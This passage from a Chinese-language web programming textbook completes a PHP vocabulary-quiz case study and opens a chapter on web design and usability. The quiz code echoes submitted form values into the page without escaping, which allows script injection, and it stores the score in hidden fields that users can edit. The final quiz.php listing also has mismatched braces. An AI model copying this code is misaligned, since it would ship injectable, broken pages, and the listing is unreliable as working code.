- 5. 增强我们的代码，以记录正确和错误答案的数量。

### 6.5.1 选择随机单词

为了对用户进行测验，我们需要能够从文件中选择5个随机单词以在页面上显示。我们可能应该选择5个使用相同词性的单词（全部形容词、全部名词等），这样用户就不能轻易通过这种方式排除一个定义。因此，我们的算法应该选择一个随机词性，打开输入文件，并反复抓取行，直到选择了5个共享相同词性的单词。

### 选择随机词性。

让我们假设词汇测验输入文件中的每个单词要么是名词、动词，要么是形容词。因此，我们只需要从这三个字符串中随机选择一个。从数组中随机选择一个元素的简单方法是打乱数组元素的顺序，然后抓取最后一个元素。我们可以使用PHP的shuffle函数随机化数组，并使用array_pop函数抓取最后一个元素，如下所示：

```
$parts_of_speech = array("noun", "verb", "adjective");
shuffle($parts_of_speech);
$answer_part = array_pop($parts_of_speech);
```

### 从输入文件中读取5个随机单词

现在是时候打开文件，读取其行，并选择5个使用此词性的随机行了。我们在上一章PHP案例研究中已经看到了一些类似的代码：你可能想回去复习一下。请回顾，文件包含由单词、其词性和其定义组成的行，由制表符分隔。示例6.41显示了输入文件words.txt的摘录。

| prothalamion | 名词 | 庆祝婚姻的歌曲 |
| --- | --- | --- |
| atrabilious | 形容词 | 易忧郁或带有忧郁的；阴郁的 |
| souse | 动词 | 腌制 |
| pyrrhic | 形容词 | 代价高昂到抵消了收益的 |

### 示例6.41 输入文件words.txt的摘录

我们将打开文件并使用file函数将其拆分为行。我们可以使用上面显示的相同shuffle技术随机重新排序行。在查看每一行时，我们将使用explode函数将其拆分为三个标记（单词、词性、定义）。如果当前行具有正确的词性，我们将把它添加到数组末尾，直到找到5个合法选择。

所有这些I/O代码都可以封装成一个接受输入文件名作为参数的函数。示例6.42显示了完整的函数。

```php
function read_words($filename) {
    $parts_of_speech = array("noun", "verb", "adjective");
    shuffle($parts_of_speech);
    $answer_part = array_pop($parts_of_speech);

    $lines = file($filename);
    shuffle($lines);

    $choices = array();
    while (count($choices) < 5) {
        $line = array_pop($lines);
        list($word, $part, $defn) = explode("\t", $line);

        if ($part == $answer_part) {
            $choices[] = $line;
        }
    }
    return $choices;
}
```

### 示例6.42 从输入文件中选择5个随机单词的函数

### 在页面上显示5个随机定义

现在让我们编写HTML来显示页面：这段代码将调用我们刚刚编写的read_words函数。该方法将返回一个包含5行的数组，包含要在页面上显示的5个合适的单词。我们将创建一个无序列表（ul），并使用foreach循环将每个5个定义显示在各自的li中作为单选按钮。由于这些单选按钮最终将成为用户提交的表单的一部分，我们将用查询参数名guess对它们进行标记。我们将在<?和?>之间的PHP表达式块中注入每个单词的定义到页面上。

请回顾本章前面提到的，当将单选按钮放入表单时，value属性尤其重要。如果我们不为5个选择中的每一个设置唯一的值，服务器将无法判断用户做出了哪个选择。最简单的解决方案是取每个定义的文本并将其作为值。我们可以这样做，因为定义中没有引号或<符号等特殊字符。（如果它们确实包含这样的字符，我们将不得不使用PHP的htmlspecialchars函数将其删除。）以下是相关代码：

```php
<ul>
<?php
$choices = read_words("words.txt");
foreach ($choices as $line) {
    list($word, $part, $defn) = explode("\t", $line);
    ?>
    <li><label>
    <input type="radio" name="guess" value="<?= $defn ?>"/> 
    <?= $defn ?>
    </label></li>
    <?php
}
?>
</ul>
```

我们还需要一种方法来决定向用户展示5个随机选择的单词中的哪一个。read_words返回的五个单词中任意一个都可以，所以让我们使用rand函数随机选择一个：

```php
$answer_index = rand(0, count($choices) - 1);
list($answer, $part, $defn) = explode("\t", $choices[$answer_index]);
```

让我们将这段代码注入到更大的HTML页面上下文中。页面将把其标题显示为h1，要猜测的单词及其词性显示为h2，表单中的5个选择列表，以及一个提交按钮。表单将提交回同一页面本身。示例6.43显示了代码。

```html
<!DOCTYPE html>
<html>
<head>
<title>GRE Vocab Quiz</title>
<link href="quiz.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>Marty's GRE Vocab Quiz</h1>

<?php
$choices = read_words("words.txt");
$answer_index = rand(0, count($choices) - 1);
list($answer, $part, $defn) = explode("\t", $choices[$answer_index]);
?>

<h2><?= $answer ?> - <?= $part ?></h2>
<form action="quiz.php" method="post">
<ul id="choices">
<?php
foreach ($choices as $line) {
list($word, $part, $defn) = explode("\t", $line);
?>
<li><label>
<input type="radio" name="guess" value="<?= $defn ?>" />
<?= $defn ?> </label></li>
<?php
}
?>
</ul>
<div><input type="submit" value="Submit" /></div>
</form>
</body>
</html>
```

### 示例6.43 在表单中显示5个随机单词的HTML

表单正在向服务器提交新数据，这就是为什么post请求方法适用于此表单的原因。示例6.43中的HTML代码生成的页面看起来非常接近我们想要的效果。图6.6显示了到目前为止的输出。我们还对页面应用了一些CSS，大部分都很简单，包括对input[type="submit"]的属性选择器，以使提交按钮的文本更大更粗，从而更容易点击。




## Marty's GRE Vocab Quiz

### libertine - 名词

- a. 道德上放纵不羁的人
- b. 无耻的不道德
- c. 一种罗马天主教教会的谴责，剥夺个人或地区的大部分圣礼和基督教葬礼
- d. 看似真实的品质或状态
- e. 反复无常、不可预测或奢侈的表现、行为或观念

![](img/b9238616310716971170a44e5b96fc70_263_0.png)

图 6.6 初始词汇测验外观

### 6.5.2 提交猜测

本章我们看到，POST 请求的查询参数可通过 PHP 中的超全局关联数组 $_POST 访问。因此，如果用户看到图 6.6 所示的屏幕并选择了选项 "b"，则元素 $_POST["guess"] 的值将为 "无耻的不道德"。

现在我们需要从服务器的角度来考虑问题。页面需要支持两种使用方式：初始访问，与我们已经编写的内容相匹配，此时应随机选择一个单词并为其呈现 5 个随机定义；以及对表单提交的响应，其中包括之前的内容，以及显示用户是否正确猜中了上一个单词。

目前，我们的代码仅提交猜测，例如前例中的 "无耻的不道德"。但如果仅凭猜测，服务器将无法判断我们是否猜对了单词。请记住，Web 请求是无状态的，因此除非我们提醒服务器，否则它不会记得我们正在尝试猜哪个单词。服务器还需要知道我们迄今总共猜了多少个单词，以及其中猜对了多少个。

#### 单词、正确数和总数的查询参数

为了向服务器提供这些信息，我们需要额外的表单查询参数。我们将添加一个名为 word 的参数，用于用户正在猜测的单词，以及名为 total 和 correct 的参数，分别用于已猜测的单词总数和正确猜测次数。但我们不希望这些参数出现在用户可见的页面上，尤其不希望用户修改它们的值。因此，表示它们的最佳选择是使用隐藏输入标签。假设我们最终会得到名为 $total 和 $correct 的变量来存储总数，标签将如下所示：

```
<input type="hidden" name="word" value="<?= $answer ?>" />
<input type="hidden" name="total" value="<?= $total ?>" />
<input type="hidden" name="correct" value="<?= $correct ?>" />
```

现在当用户提交猜测时，$_POST 的内容将如下所示：

#### 数组

```
(
    [guess] => full of excessive talk; wordy
    [word] => loquacious
    [total] => 0
    [correct] => 0
)
```

如我们所说，页面现在以两种模式运行：一种是用户已提交猜测，我们需要判断是否正确；另一种是用户刚刚到达页面。为了判断当前处于哪种模式，我们将检查 `$_POST` 的内容。如果其中包含我们预期的查询参数元素，则这必定是一次猜测提交。如果其中一个参数存在，我们将把 `$_POST` 的内容解包到变量中以便进一步处理。

```
$correct = 0;
$total = 0;
if (isset($_POST["guess"])) {
    # a form post
    $answer = $_POST["word"];
    $guess = $_POST["guess"];
    $correct = $_POST["correct"];
    $total = $_POST["total"];
    $total++; # because the user has now answered one more question
    ...
}
```

#### 检查用户猜测是否正确

现在我们有了提交的信息，必须判断用户的猜测是否正确。为此，我们需要打开输入文件并找到用户正在猜测的单词所在的行，然后将单词的实际定义与用户的猜测进行比较。如果匹配，我们将给用户加一分并显示 "Correct" 消息。如果不匹配，我们将显示 "Incorrect" 消息，并告诉用户文件中该行找到的正确定义。这里有一个特殊之处：file 函数会在每行末尾保留 `\n` 字符，这可能会干扰我们对猜测与行定义的比较，因此我们将在 explode 每行之前，先对每行调用 trim 来移除任何潜在的多余空白。

为了帮助我们完成此操作，让我们编写一个名为 `get_definition` 的函数，它在文件中查找包含特定单词的行，并返回该单词的定义：

```
function get_definition($answer, $filename) {
    foreach (file($filename) as $line) {
        list($word, $part, $defn) = explode("\t", trim($line));
        if ($answer == $word) {
            return $defn;
        }
    }
    return NULL; # word not found; should not ever get here
}
```

现在我们可以在页面中编写代码，使用 `get_definition` 来检查用户是否猜对了或猜错了。

```
$defn = get_definition($answer, $FILENAME);
if ($defn == $guess) { # user guessed definition correctly
    $correct++;
    ?>
    <h2>Correct!</h2>
    <?php
} else {
    ?>
    <h2>Incorrect; the correct definition was:<br /> "<?= $defn ?>"</h2>
    <?php
}
```

在完成上述所有处理后，我们了解了关于用户猜测、总猜测次数和正确猜测次数所需的一切。我们可以在页面标题中显示这些信息：

```
<h3>Your score: <?= $correct ?> / <?= $total ?></h3>
```

### 6.5.3 最终文件内容

在完成前面各部分的所有更改后，quiz.php 和 quiz.css 的完整代码分别显示在示例 6.44 和示例 6.45 中。

```
<!DOCTYPE html>
<html>
<head>
<title>GRE Vocab Quiz</title>
<link href="quiz.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>Marty's GRE Vocab Quiz</h1>
<?php
$FILENAME = "words.txt";
$correct = 0;
$total = 0;
if (isset($_POST["guess"])) {
    $answer = $_POST["word"];
    $guess = $_POST["guess"];
    $correct = $_POST["correct"];
    $total = $_POST["total"];
    $total++;
}
$defn = get_definition($answer, $FILENAME);
if ($defn == $guess) { # user guessed definition correctly
    $correct++;
    ?>
    <h2 class="correct">Correct!</h2>
```

```
<?php
} else {
    ?>
<h2 class="incorrect">
Incorrect; the correct definition was: <br />
<?= $defn ?>
</h2>
<?php
}
?>
<h3>Your score: <?= $correct ?> / <?= $total ?></h3>
<?php
}
$choices = read_words($FILENAME);
$answer_index = rand(0, count($choices) - 1);
list($answer, $part, $defn) = explode("\t", $choices[$answer_index]);
?>
<h4><?= $answer ?> - <?= $part ?></h4>
<form action="quiz.php" method="post">
<ul id="choices">
<?php
foreach ($choices as $line) {
    list($word, $part, $defn) = explode("\t", trim($line));
    ?>
    <li>
    <label>
    <input type="radio" name="guess" value="<?= $defn ?>" />
    <?= $defn ?>
    </label>
    </li>
    <?php
}
?>
</ul>
<div>
<input type="hidden" name="word" value="<?= $answer ?>" />
<input type="hidden" name="total" value="<?= $total ?>" />
<input type="hidden" name="correct" value="<?= $correct ?>" />
<input type="submit" value="Submit" />
</div>
</form>
</body>
</html>
```

```
<?php
# Reads the given file name looking for a line about the given word.
# Returns the definition of that word.
function get_definition($answer, $filename) {
    $lines = file($filename);
    foreach ($lines as $line) {
        list($word, $part, $defn) = explode("\t", trim($line));
        if ($answer == $word) {
            return $defn;
        }
    }
    return NULL; # word not found; should not ever get here
}

# Reads the given file name and returns an array of 5 randomly
# chosen lines representing 5 words of the same part of speech.
function read_words($filename) {
    $parts_of_speech = array("noun", "verb", "adjective");
    shuffle($parts_of_speech);
    $answer_part = array_pop($parts_of_speech);

    $lines = file($filename);
    shuffle($lines);

    $choices = array();
    while (count($choices) < 5) {
        $line = array_pop($lines);
        list($word, $part, $defn) = explode("\t", $line);

        if ($part == $answer_part) {
            $choices[] = $line;
        }
    }

    return $choices;
}
?>
```

#### 示例 6.44 quiz.php 的最终内容




## 示例 6.45 quiz.css 的最终内容

```css
body {
  background-color: white;
  font-family: Garamond, serif;
  font-size: 14pt;
}
.correct { color: #00aa00; }
.incorrect { color: #aa0000; }
div { text-align: center; }
h1 { margin-top: 0em; }
h4 {
  font-size: 20pt;
  margin-bottom: 0em;
  margin-top: 2em;
}
input[type="submit"] {
  font-size: 18pt;
  font-weight: bold;
}
ul#choices {
  list-style-type: lower-alpha;
}
ul#choices li {
  font-size: 14pt;
  padding-bottom: 0.2em;
  padding-top: 0.2em;
}
```

## 章节总结

- HTML 表单是网页上的一组 UI 控件，允许用户向 Web 服务器提交信息。
- 信息通过 URL 末端的文本发送到服务器，称为查询字符串。
- HTML 拥有用于创建用户界面控件的元素，例如 select 和 textarea。
- input 标签用于创建多种控件，例如复选框、单选按钮和文本框，具体取决于标签内给定的 type 属性。
- 控件可以分组在 fieldset 内，并可带有可选的 legend 标签。
- 控件可以像其他元素一样使用 CSS 样式设置，通常是通过在控件上放置 id 或 class 属性。CSS 属性选择器可以帮助你选择特定的表单控件。
- 查询参数必须进行 URL 编码，以确保 URL 中的特殊字符不会被误解。
- 表单数据在 HTTP 中有两种发送方式：GET 请求，将表单参数编码到请求 URL 中；POST 请求，将表单参数放入请求的数据包中。
- PHP 拥有关联数组，其索引可以是非整数值。有一组特别有用的关联数组称为超全局变量，可以在代码中的任何位置访问。
- 表单数据可以在 PHP 中通过检查超全局数组 $_GET 和 $_POST 的内容来处理。关于上传文件的信息存储在 $_FILES 数组中。

## 参考资料

- W3C HTML 控件: http://www.w3.org/TR/html4/interact/forms.html
- W3Schools HTML 表单教程 http://www.w3schools.com/html/html_forms.asp
- EchoEcho.com UI 控件教程: http://www.echoecho.com/htmlforms04.htm
- 浏览器兼容性和表单控件样式设置: a) http://www.456bereastreet.com/archive/200409/styling_form_controls/
- 字符 URL 编码列表: b) http://www.w3schools.com/TAGS/ref_urlencode.asp
- HTML5 规范，input 元素: http://www.w3.org/TR/html5/the-input-element.html
- HTML5 表单教程: http://www.html5rocks.com/en/tutorials/forms/html5forms/
- 样式设置和布局表单: http://www.quirksmode.org/css/forms.html
- 表单 CSS 技巧: http://www.picment.com/articles/css/funwithforms/
- 使用 CSS 设计花哨的表单: http://www.stixpoint.com/article/fancy-form-design-css/
- PHP 超全局变量: http://www.php.net/manual/en/reserved.variables.php
- PHP 处理文件上传: http://www.php.net/features.file-upload

# 第 7 章 Web 设计

### 我的网站

- 首页 >
- 生活 >
- 艺术 >
- 照片 >
- 个人简介 >
- 链接 >

欢迎...

![](img/b9238616310716971170a44e5b96fc70_270_0.png)

## 简介

在过去的几个章节中，我们已经了解了使用 HTML 和 CSS 创建网页的大量语法。你现在应该拥有足够的知识来创建包含各种不同内容和外观的相当复杂的网站。然而，仅仅知道有哪些标签和属性是不够的。如今，每个人都在使用网络，包括计算机技能有限的人。要使网站成功，网站必须设计良好，以便易于理解和易于使用。本章包含了关于如何设计可用且有吸引力的网站的各种建议和经验法则的总结。Web 设计的一般主题是一个冗长的话题，有整本书专门介绍。为了进一步阅读，我们推荐 Steve Krug 的 *不要让我思考*。

### 章节大纲

- 7.1 用户中心设计
- 7.1.1 典型用户
- 7.1.2 视觉设计概念
- 7.1.3 设计过程
- 7.2 页面布局
- 7.2.1 总体外观
- 7.2.2 主页
- 7.2.3 导航和链接
- 7.2.4 表单和 UI 控件
- 7.3 无障碍访问
- 7.3.1 无障碍访问问题
- 7.3.2 无障碍访问检查表

## 7.1 用户中心设计

对于新手 Web 程序员来说，创建网站的“难”部分很可能涉及让网站的功能和代码运行起来：创建数据库、Web 服务、Ajax 请求、JavaScript 行为以及为网站完成大部分繁重工作的其他代码。相比之下，网站的外观和易用性可能显得微不足道。因此，有时 Web 程序员并不十分重视网站创建中的设计方面。

但你的网站设计至关重要：它是用户与你的网站交互的唯一方式。如果你的网站令人困惑、难以使用，甚至只是难看，访问者就会离开你的页面，你在后端的所有辛勤工作都将付诸东流。我们希望在网站中实现的质量是可用性，即你的网站能够被访问它的用户理解和学习的能力。

### 可用性

衡量一个人能够多有效地浏览界面、在其中查找信息并实现特定目标。

在现代 Web 应用程序时代，用户体验从未像现在这样重要。吸引人且易于使用的网站的普及提高了现代 Web 用户的期望，而且由于数以百万计的替代网站往往只需一次 Google 搜索即可找到，如果网站不能立即“看起来”有希望，用户就不愿意给它机会。设计在计算中的重要性如此之大，以至于计算机科学中有一个专门研究计算机与人之间交互的领域，恰当地命名为人机交互（HCI）。

设计在应用程序中的重要性可能会让那些不认为自己很有艺术天赋的开发者感到沮丧，因为有些人可能认为创建一个设计良好的网站需要大量的艺术天赋。然而，在这种情况下，“设计”与其说是关于美学，不如说是关于用户体验。你的网站为用户提供的体验是广泛因素的结果，从页面的美学到内容的组织再到控件的可用性。

虽然艺术是很难教授的东西，但设计不是：有一些规则和原则可以遵循来构建设计良好的应用程序。在本节中，我们将介绍一套指南和技巧，帮助你创建吸引人且可用的网站。

### 7.1.1 典型用户

在如此关注用户体验的情况下，理解这个“用户”究竟是谁很重要。虽然典型用户因网站而异，但可以做出一些概括性的描述来刻画大多数 Web 用户。

将用户视为正在进行热切搜索信息、功能或产品的人。访问者会快速扫描页面的标题、链接和图标，寻找看起来能带他们去想要的东西的内容。他们会点击第一个看起来有希望的链接并扫描页面。如果在这个新页面上没有感兴趣的内容，访问者就会点击后退按钮并继续搜索。

用户希望搜索过程快速而仓促，说明和长篇文字常常被忽略。用户希望高效地浏览页面，而阅读会占用宝贵的时间。当用户访问你的页面时，其功能应该立即清晰。访问者应该能够非常快速地确定：“这个网站对我有价值吗？我可以用它来得到我想要的东西吗？”

在 Steve Krug 的优秀 Web 可用性书籍 *不要让我思考*（如果你想了解更多 Web 设计知识，我们强烈推荐这本书）中，他提出了可用性的第一定律，与书名相同：“不要让我思考！”换句话说，你的网站的外观和设计应该足够简单，以便用户能够快速找到正确的链接或信息，而不需要花费大量时间思考。并非每个网站都能完全简单，但许多网站使事情变得不必要地复杂，导致用户感到沮丧或离开网站。

一点健康的悲观主义可以是一种健康的设计技能。假设你的用户大部分是文盲、不耐烦、笨拙，有时甚至充满敌意。然后设计你的网站。典型用户的行为更像图 7.1 中的笨蛋而不是极客。

![](img/b9238616310716971170a44e5b96fc70_272_0.png)

![](img/b9238616310716971170a44e5b96fc70_272_1.png)

我们设计的用户

实际用户

图 7.1 Web 开发者对用户的期望

我们说这些话并不是为了贬低用户。大多数用户并不愚蠢；他们只是有比学习如何使用设计糟糕的网站更好的事情要做，因此他们常常在不仔细阅读页面或担心后果的情况下继续点击。因为访问者不会在网站上阅读复杂的说明，你必须设计以获得即时满足。





## 7.1.2 视觉设计概念

由于用户不耐烦且不会详细阅读页面，我们必须针对这种行为进行设计。以下是创建视觉设计良好的网站的一些一般准则和最佳实践。下面展示了一些违反这些准则的反面教程截图；这些示例取自 Vincent Flanders 创建的 Web Pages that Suck 网站，该网站突出展示了构建糟糕的页面。

保持每个页面的文本简短。Krug 提出了可用性的第三定律，他敦促开发者删除页面上一半的文字，然后尝试再删除剩余内容的一半。剩下的内容将是最应该占据页面的重要内容。在你冗长的页面上尝试这个练习，看看会有什么结果。

将最重要的内容放在页面顶部。一个好的经验法则是查看加载页面时出现的第一屏信息。它是否包含网站上最重要的信息和链接？或者用户是否需要向下滚动页面才能获取重要信息？如果需要滚动才能到达最重要的内容，请重新组织或缩减内容以纠正这一点。相关的想法是，你应该尽可能避免需要水平滚动条的内容，因为大多数用户讨厌左右滚动屏幕。

使用格式来指示相对重要性和分类。页面应该易于浏览和扫描，用户的眼睛会立即被页面上大的、色彩鲜艳的或位于显眼位置的元素所吸引。为了利用这一点，请确保你的网站在页面上的关键词或短语中使用标题、列表以及粗体/斜体格式等元素。在标题和标题中编写直截了当、信息丰富的文本。但不要通过每隔一个词就加粗来让用户疲劳；将强调格式保留给最重要的内容。

图 7.2 所示的网站在太少的屏幕空间上塞入了大量内容。它也没有将最重要的内容放在第一位，并且内容被分成了太多列。很难判断哪些内容是重要的；每个像素似乎都在向用户尖叫，争夺注意力。

![](img/b9238616310716971170a44e5b96fc70_273_0.png)

图 7.2 布局杂乱的网站

仔细选择字体和字体大小。大多数网络内容在屏幕上使用无衬线字体（如 Helvetica 或 Arial）效果最好。选择足够大的字体大小，以便典型用户能够阅读。

谨慎使用颜色和背景。许多经验不足的网页作者试图以错误的方式美化网站，结果在页面上到处泼洒刺眼的颜色。在许多情况下，纯白背景上的纯黑文本效果最好。文本后面的平铺背景图片往往会使文本更难阅读，因为它们引入了视觉噪声并降低了对比度。图 7.3 展示了一个颜色和视觉干扰过多的页面。另一个常见的缺陷是选择的文本颜色与其背后的背景对比度不够高。例如，有些网站使用 #666 或 #999 这样的灰色文本颜色，而不是黑色。在白色背景上这很难阅读。许多设计师还忘记，一些用户有视觉障碍，例如红绿色盲，因此无法区分他们添加到网站中的某些颜色信息。

![](img/b9238616310716971170a44e5b96fc70_274_0.png)

图 7.3 滥用颜色

组织你的内容。你的内容应该经过结构化，以避免过长的页面。将大篇幅的文本拆分为子页面，并提供一个概述来解释各个部分的内容。在这些页面之间提供易于使用的导航，以便用户可以在网站上浏览。

保持一致。在整个网站上对相同的操作使用相同的名称。（例如，不要在一个页面上称其为 "Search"，在另一个页面上称其为 "find"）。在网站的每个页面上都包含常见元素，例如共享的导航栏或共享的标题和格式。使用通用的配色方案和字体方案，使网站上的所有页面都具有相似的外观和感觉。

不要过于创意：独特的外观并不总是好的。传统设计的优势在于其熟悉性，从而减少了用户熟悉网站所需的时间。丹麦可用性工程师 Jakob Nielsen 提出了 Web 用户体验的 Jakob 定律：用户大部分时间花在其他网站上，因此他们正是在那里对 Web 的运作方式形成期望。使用用户能够识别的常见图标、短语和术语。例如，如果你的网站允许用户排队购买商品，请将其称为购物车（Shopping Cart）。用户知道购物车是什么，并且在其他网站上见过这个类比。

图 7.4 所示的网站，讽刺的是对于一家设计公司来说，它要求用户点击人脑图片的各个部分才能进入网站的各个区域。页面没有给用户任何关于每个部分会做什么或如何在网站上找到各种信息的线索。这极其不直观。

![](img/b9238616310716971170a44e5b96fc70_274_1.png)

图 7.4 非传统的网站布局和导航

## 7.1.3 设计过程

由于设计很重要，在实际编写网站之前，请留出时间详细处理网站的设计。设计阶段通常涉及与想要创建网站的客户或网站的实际用户进行交互。

### 绘制网站图

许多设计师首先通过绘制网站页面层次结构及其之间连接的粗略草图来开始。这些被称为 *分镜图* 或 *流程图*。图 7.5 显示了一个示例分镜图。相关的想法是将所有页面的层次结构写成一个称为 *站点地图* 的列表。你还可以像右侧图所示那样绘制单个页面布局的粗略图像。这些图像不需要漂亮；其目的是快速绘制它们，以给你带来想法并找出重要问题。

![](img/b9238616310716971170a44e5b96fc70_275_0.png)

图 7.5 网站分镜图和单个页面布局草图

### UI 原型设计和用户研究

*原型设计* 是创建网站粗糙、未完成版本的行为。你可以使用原型与用户坐下来，引导他们完成网站上的使用任务。原型可以是一组仓促编写的 HTML 页面，但这要求你实际上为网站编写代码。编写代码需要很长时间，设计师和其他没有编程知识的人不容易完成。

另一种方法是使用绘制的纸张来表示页面，创建一个 *纸质原型*。你向志愿者展示页面，并要求他们完成网站上的一个称为 *用例* 的特定任务。用户指示他想要点击的内容，然后你向他们展示一个新页面或内容。这个练习可以帮助设计师意识到哪些任务对用户来说并不明显，或者哪些内容难以注意或发现。以这种方式与用户交互并记录结果称为 *用户研究*。还有其他从用户那里收集信息的方法，例如调查或网站监控。

![](img/b9238616310716971170a44e5b96fc70_275_1.png)

图 7.6 纸质原型

### 自我检查

- 1. 良好的设计和可用性对网站为什么重要？
- 2. 典型的 Web 用户行为如何，这如何影响网站设计？
- 3. 在页面上放置最重要内容的好位置在哪里，为什么？
- 4. 什么是 Web 用户体验的 Jakob 定律，为什么遵循它是个好规则？
- 5. 为什么在纸上创建网站原型可能比在代码中创建更好？

## 7.2 页面布局

网站外观的另一个重要方面是页面布局：应该显示什么内容，元素应该放在哪里，以及元素之间应该如何间隔。页面布局往往能决定用户体验的成败。一个干净、有条理且易于导航的页面将让用户专注于你网站的服务。一个令人困惑或混乱的页面会让用户感到沮丧和分心，甚至可能完全失去对你网站的耐心。

### 7.2.1 总体外观

典型用户是一个浏览者，即不耐烦且不详细阅读页面的人。你的网站布局应该以一种方式结构化，让浏览者能够找到他们想要的内容。以下是关于网站整体布局和外观的一些一般准则和最佳实践。

保持简洁。杂乱会给访问者带来视觉干扰。当有太多事物试图吸引用户注意力时，布局就会显得凌乱且令人困惑。放置随意的元素、分散注意力的背景、动画以及过度使用图形都是杂乱的迹象。使用结构和组织来防止杂乱进入你的页面。

在布局中留出大量空白。你的网站不需要每个像素都塞满内容。许多用户发现简单、无杂乱、朴素的布局最令人愉悦。Google 是一个著名的例子，该网站部分因为其干净和基本的布局而声名鹊起。（很难记住，当 Google 推出时，大多数搜索引擎都有充满子菜单和实用程序的巨大布局。Google 改变了游戏规则。）

偏好左对齐或两端对齐。一些经验不足的开发人员过度使用内容上的居中和右对齐。但是左对齐是英语和许多其他语言中最常见的样式，偏离这一期望太远的页面可能会以不好的方式脱颖而出。将居中保留给标题和图形等关键元素。不要将所有段落和其他文本都居中对齐，如图 7.7 所示的图像。

![](img/b9238616310716971170a44e5b96fc70_276_0.png)

图 7.7 过度使用居中

仔细选择宽度和列。许多网站都有多列信息。但是拥有多列要求用户读完一列，然后回到下一列顶部，再向下读，依此类推。如果列太多，或者它们的内容似乎被任意分配，用户会感到沮丧。一个典型的网站有一个用于大部分内容的中心列，加上左侧和/或右侧可能有一个较小的列用于其他信息，例如导航栏、链接或故事。超过这个通常就是自找麻烦。





然而，列数过少同样糟糕。如今许多用户使用宽屏显示器，如果段落文本被允许拉伸至屏幕宽度的100%，看起来会很奇怪。用户不喜欢阅读异常宽的行。出于这个原因，许多网站将文本包裹在带有最大宽度或多列的div中，以提高可读性。

图7.8所示的Ars Technica网站具有多种查看模式。当以单宽列显示内容时，故事文本会横跨整个页面，使其更难阅读。图中的多列视图更具视觉美感且易读。

![](img/b9238616310716971170a44e5b96fc70_277_0.png)

图7.8 单宽列与多列布局

使用图片、标题和空白来分隔文本。如果发现自己连续写了许多段文本，请考虑添加一些格式来打断流程。许多用户在第一次看到页面时，会在脑海中形成页面外观的视觉“快照”。如果页面只是一堵文本墙，就更难记住它长什么样。

## 7.2.2 主页

任何网站最重要的部分之一是主页，即访问网站的用户首先看到的页面。一个好的主页至少包含以下元素：

- 网站的名称和/或标志
- 关于网站目的或功能的一些信息
- 导航到网站其他部分的链接

《不要让我思考》的作者Steve Krug建议将主页视为用户高速驾驶时阅读的广告牌。首页应具有设计良好的广告牌的类似特质：它应该能吸引用户的注意力，并能快速阅读和理解。

为了举例说明可用性，让我们来看看华盛顿大学（作者的母校）及其竞争对手华盛顿州立大学的录取主页之间的差异。假设我们是一名来自社区学院的转学生，试图找出哪些课程可以从我们的社区学院转学到这些大学。哪个网站最有效？

UW的录取页面如图7.9所示。图片按首先吸引眼球的顺序编号。我们首先关注的是“Admissions”。从那里，我们的视线开始沿着黄色列向下移动。我们浏览该列，推断它在讨论本科招生，该列以“Apply Now”按钮结束。我们目前不想申请UW；我们只是想看看哪些课程可以转学，所以开始寻找转学生选项。下一列讨论研究生招生，我们跳过它，然后看到一个“other options”圆圈。其他选项列表不符合我们要找的内容，但“Continuing Education”是最接近的匹配，所以我们点击它。这并没有引导我们找到想要的内容，所以我们必须返回并重试。

将UW的页面与图7.10所示的WSU录取页面进行对比。浏览WSU的页面几乎不需要思考。标题排列自然，视线从第一个标题流向子标题，再沿项目符号列表向下。快速浏览此列表会显示一个名为“Transfer information”的链接。我们点击它，页面上的第一个链接之一显示“Transfer Course Equivalents”。

WSU的录取页面设计简洁、简单。颜色对比度良好，浏览页面很愉快。相比之下，从UW的录取页面查找信息是一个更具认知负荷的过程。它的设计更具创意，但因此导航更加令人困惑。不清楚页面是否会提供我们所寻求的信息，因此我们需要更仔细地检查页面元素。即使我们决定点击某个链接，该链接也会将我们带到错误的页面。

![](img/b9238616310716971170a44e5b96fc70_278_0.png)

图7.9 华盛顿大学录取页面

![](img/b9238616310716971170a44e5b96fc70_278_1.png)

图7.10 华盛顿州立大学录取页面

从可用性角度来看，在这种情况下WSU明显胜过UW。我们希望录取页面的可用性不会成为学生选择大学的重要因素！

## 基于网格的布局设计

在完全空白的画布上设计干净、有条理的布局可能很困难。网页通常由多个组件组成（例如页眉、页脚、导航栏、主体），而弄清楚如何在保持布局有条理的同时对所有内容进行大小调整和定位并非易事。

一种策略是在正方形网格上布置你的设计。其理念是在网格单元格内创建区域来定义页面的组件。由于网格具有固有且一致的结构，使用网格制作的设计通常是平衡且有条理的。与“空白画布”方法相比，将页面组件的大小和位置限制在网格内也显著缩小了所需的设计决策范围。更少的决策使设计能够更快地制作出来。图7.11展示了这种技术的示例。

![](img/b9238616310716971170a44e5b96fc70_279_0.png)

你的网格的确切大小和形状取决于你的偏好，但列应该均匀间距且彼此大小相等（边缘不应被截断）。资源中列出了一篇讨论网格设计具体细节的优秀文章。

## 屏幕分辨率

在设计布局时，屏幕分辨率是另一个需要牢记的因素。并非每个访问你网站的访客都会拥有相同的显示器尺寸，因此考虑布局宽度及其在其他屏幕上的显示效果很重要。过宽的布局可能会导致难看的水平滚动条。使用流式布局（基于百分比而非确切数字的尺寸）可以帮助避免分辨率问题。

一些设计师不喜欢流式布局，因为它们对设计施加了困难的限制。绝大多数网络用户的屏幕分辨率为1024x768或更高，因此许多人认为使用1024px作为最小预期屏幕宽度是安全的。一种流行的布局宽度约为950px，因为浏览器需要一些额外像素来容纳滚动条。

## 设计灵感

虽然网页设计并非完全是一门艺术，但它仍然是一种需要练习才能完善的技能。学习如何设计可用且视觉吸引人的网站的最佳方法之一，是从做得正确的网站中学习。当你访问一个你喜欢其布局的网站时，试着弄清楚布局的哪些方面让你觉得有吸引力。看看该网站与你自己的设计有何不同，并思考如何将此类元素融入你自己的布局中。

当然，我们不建议你公然抄袭网站的外观和感觉，但尝试模仿其他网站的设计方面可以帮助提高你作为设计师的技能。有些网站仅用于展示设计良好的网页，一些指向它们的链接可以在参考文献中找到。

## 7.2.3 导航和链接

使用任何网站的一个关键方面是能够在各种页面和内容中找到方向。模糊或笨拙的导航是访客沮丧的常见来源，正如本章前面的示例所见。这里我们列出一些常见的令人讨厌的导航方案：

- **框架：** 框架不仅丑陋、过时且不符合W3C标准，而且是缺乏经验的网页程序员的典型标志。使用框架的唯一原因是当你确实想要并排显示多个网页，且一个框架的导航与另一个框架的导航独立时。例如，几种编程语言的在线API使用框架将函数和类名称与其文档分开。
- **闪屏：** 闪屏是在用户可以访问网站主页之前显示的页面。虽然在某些情况下闪屏可能有用甚至被法律要求（例如赌博网站前的法律警告），但通常它们只是惹恼访客。
